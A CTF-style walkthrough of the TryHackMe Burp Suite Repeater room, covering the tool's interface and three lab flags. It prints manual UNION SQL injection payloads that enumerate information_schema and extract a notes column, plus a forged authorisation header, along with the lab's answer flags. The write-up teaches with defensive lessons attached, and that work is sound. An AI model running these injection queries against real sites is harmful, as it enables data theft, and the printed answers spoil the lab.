# Burp Suite: Repeater

![114 Burp Suite: Repeater](../assets/burpsuiterepeater.jpg)

- **Room:** https://tryhackme.com/room/burpsuiterepeater
- **Difficulty:** Info
- **Duration:** 60 min
- **Type:** Guided lab — Burp Suite module (Basics → Repeater → Intruder), theory questions plus three flag exercises against a target VM
- **Creator:** Not stated on the room page
- **Official description:** "Learn how to use Repeater to duplicate requests in Burp Suite."

## Learning objectives

- Explain what Repeater is for: modifying and resending captured requests repeatedly for manual endpoint testing, or crafting requests from scratch — like cURL with a GUI.
- Identify the six Repeater interface sections: Request List, Request Controls, Request and Response View, Layout Options, Inspector, and Target.
- Send a captured Proxy request to Repeater (right-click → Send to Repeater, or `Ctrl+R`), edit it, resend it, and step through edit history.
- Use the Message Analysis Toolbar views — Pretty, Raw, Hex, Render — plus "Show non-printable characters" (for example `\r\n` line endings).
- Use Inspector to view and edit Request Attributes, Query Parameters, Body Parameters, Cookies, and Request Headers, and to view Response Headers in tabular form.
- Apply Repeater practically: add a custom header, fuzz a numeric endpoint into a 500 error, and perform a manual UNION SQL injection.

## Tools used

Burp Suite (Proxy, Repeater, Inspector), a browser routed through Burp (Firefox with FoxyProxy), the TryHackMe AttackBox or your own machine, and the target lab VM. cURL is mentioned only as a conceptual comparison.

## Diagrams

### Proxy to Repeater workflow

```mermaid
flowchart LR
    A[Browser via FoxyProxy] --> B["Burp Proxy<br/>intercept / HTTP history"]
    B -->|"Right-click Send to Repeater<br/>or Ctrl+R"| C["Repeater<br/>Request view populated"]
    C --> D[Edit raw request<br/>or edit via Inspector]
    D -->|Send| E[Target VM]
    E --> F["Response view<br/>Pretty / Raw / Hex / Render"]
    F -->|Change one thing, resend| D
```

*Diagram: capture once in Proxy, then loop edit–send–compare in Repeater, changing one variable at a time. Diagram created for this writeup.*

### Task 8 UNION SQL injection chain

```mermaid
flowchart TD
    A["GET /about/2 captured to Repeater"] --> B["Add apostrophe: /about/2'"]
    B --> C["500 error leaks query:<br/>SELECT firstName,lastName,pfpLink,role,bio<br/>FROM people WHERE id = ..."]
    C --> D["UNION ALL SELECT group_concat(column_name),<br/>null,null,null,null FROM information_schema.columns<br/>WHERE table_name='people'"]
    D --> E["8 columns found, including notes<br/>CEO id = 1"]
    E --> F["0 UNION ALL SELECT notes,null,null,null,null<br/>FROM people WHERE id = 1"]
    F --> G[Flag in the notes field]
```

*Diagram: a verbose SQL error leaks the schema, so enumeration collapses to one `group_concat` query and one extraction. Diagram created for this writeup.*

## Methodology

### Setup (Task 1)

Start the lab machine and the AttackBox (if not using your own machine), start Burp Suite, and route your browser through the Burp Proxy. The room recommends completing Burp Basics first.

### Tasks 2–5 — Interface, views, and Inspector

- **What is Repeater?** The manual-testing workbench. Its six sections are Request List, Request Controls, Request and Response View, Layout Options, Inspector, and Target. **Inspector** gives the more intuitive, tabular control over a request.
- **Basic usage:** capture any request in Proxy and send it to Repeater (`Ctrl+R`) — the **Request** view populates. Click Send to fill the Response view. Edit something (for example `Connection: close` → `open`) and watch the response change (`keep-alive`); the buttons beside Send step through your edit history.
- **Message Analysis Toolbar:** Pretty is the everyday formatted view; Raw shows exact bytes; Hex shows the hex dump; **Render** visualises the page as it would appear in a web browser. "Show non-printable characters" exposes `\r\n` header line endings.
- **Inspector:** tabular editing of Request Attributes, Query Parameters, **Body Parameters** (the section specific to POST requests), Cookies, and Request Headers, plus Response Headers. Inspector and the raw editor are two views of the same request — edits in one rewrite the other.

### Task 6 — Practical example: the header flag

1. Capture a request to `http://MACHINE_IP/` in Proxy, send it to Repeater, and Send once to see the page source.
2. Add a custom header, via Inspector or by typing it in the raw request. Spelling matters — British "s", exactly as the room states:

```http
FlagAuthorised: True
```

3. Send again; the flag appears in the response.

**Answer: `THM{Yzg2MWI2ZDhlYzdlNGFiZTUzZTIzMzVi}`**

The lesson: the server authorises based on a header any client can set. Never trust client-supplied headers for access control.

### Task 7 — Challenge: force a 500 error

1. Turn intercept **off**, browse `http://MACHINE_IP/products/`, and click "See More" to reach a numeric endpoint such as `/products/3`.
2. Turn intercept **on**, capture a numeric products request in Proxy, and forward it to Repeater.
3. Change the trailing number to an extreme input. A negative value works reliably:

```text
GET /products/-1
```

(A merely large positive number such as 999999 only returns "page not found".) The server throws a 500 Internal Server Error — and the error page contains the flag.

**Answer: `THM{N2MzMzFhMTA1MmZiYjA2YWQ4M2ZmMzhl}`**

The lesson: validate IDs as integers in an expected range, and never put secrets or stack traces in error pages.

### Task 8 — Extra-mile challenge: UNION SQL injection

1. Capture `http://MACHINE_IP/about/2` and send it to Repeater.
2. Confirm injection with an apostrophe: `GET /about/2'` returns a 500 whose verbose error leaks the query — `SELECT firstName, lastName, pfpLink, role, bio FROM people WHERE id = 2'`. That gives you the table (`people`) and column count (5) for free.
3. Enumerate all columns at once. Use ID `0` so the original query returns nothing and your injected row renders first, and pad with `null` to match 5 columns:

```text
/about/0 UNION ALL SELECT group_concat(column_name),null,null,null,null
  FROM information_schema.columns WHERE table_name="people"
```

Result: `id, firstName, lastName, pfpLink, role, shortRole, bio, notes`. The interesting column is `notes`.
4. The CEO, Jameson Wolfe, is ID `1` (from his `/about/` profile URL). Extract his notes:

```text
/about/0 UNION ALL SELECT notes,null,null,null,null FROM people WHERE id = 1
```

**Answer: `THM{ZGE3OTUyZGMyMzkwNjJmZjg3Mzk1NjJh}`**

(URL-encode spaces and quotes as needed when editing the raw request; Repeater can encode the selection for you.)

### Task 9 — Conclusion

Confirm you can use Burp Suite Repeater. The next room in the module is Burp Suite Intruder.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 Introduction | Let's get started! | No answer needed |
| 2 What is Repeater? | Which sections gives us a more intuitive control over our requests? | `Inspector` |
| 3 Basic Usage | Which view will populate when sending a request from the Proxy module to Repeater? | `Request` |
| 4 Message Analysis Toolbar | Which option allows us to visualize the page as it would appear in a web browser? | `Render` |
| 5 Inspector | Which section in Inspector is specific to POST requests? | `Body Parameters` |
| 6 Practical Example | What is the flag you receive? | `THM{Yzg2MWI2ZDhlYzdlNGFiZTUzZTIzMzVi}` |
| 7 Challenge | Enable intercept again and capture a request to one of the numeric products endpoints in the Proxy module, then forward it to Repeater. | No answer needed |
| 7 Challenge | See if you can get the server to error out with a "500 Internal Server Error" code by changing the number at the end of the request to extreme inputs. What is the flag you receive when you cause a 500 error in the endpoint? | `THM{N2MzMzFhMTA1MmZiYjA2YWQ4M2ZmMzhl}` |
| 8 Extra-mile Challenge | Exploit the union SQL injection vulnerability in the site. What is the flag? | `THM{ZGE3OTUyZGMyMzkwNjJmZjg3Mzk1NjJh}` |
| 9 Conclusion | I can use Burp Suite Repeater! | No answer needed |

Note: Verification — slug `burpsuiterepeater`, Info difficulty and 60 min duration verified against the completed-room card; description, task titles, and questions verified against the official room page. All three flags agree across multiple walkthroughs. Caveats: the header is `FlagAuthorised` (British spelling) per the room — some walkthroughs mistype it with a "z". Task 5's section is headed "Request Body Parameters" in the room text; `Body Parameters` is the accepted walkthrough answer. Older walkthroughs use earlier task titles ("Views", "SQLi with Repeater"); the current titles above are the live ones.

## Key takeaways

- **Repeater is the manual-testing loop:** capture once in Proxy, then edit–send–compare, changing one variable at a time.
- **Inspector and raw are the same request.** Tabular edits rewrite the raw bytes; know both views.
- **Pretty for everyday work, Raw/Hex for exact bytes, Render only for a visual check.** Non-printables expose `\r\n` structure when a request misbehaves.
- **All three flags are the same root cause:** the server trusts client-supplied values — a forged authorisation header, an unvalidated negative product ID, and an injectable `/about/ID`.
- **Verbose SQL errors collapse enumeration.** The leaked query gave table and column count; `group_concat()` plus invalid ID `0` plus `null` padding is the reusable UNION pattern.
- **Defence:** parameterised queries, integer/range validation on IDs, generic error pages, and never authorise on client-set headers.

## Sources

- Official room: https://tryhackme.com/room/burpsuiterepeater
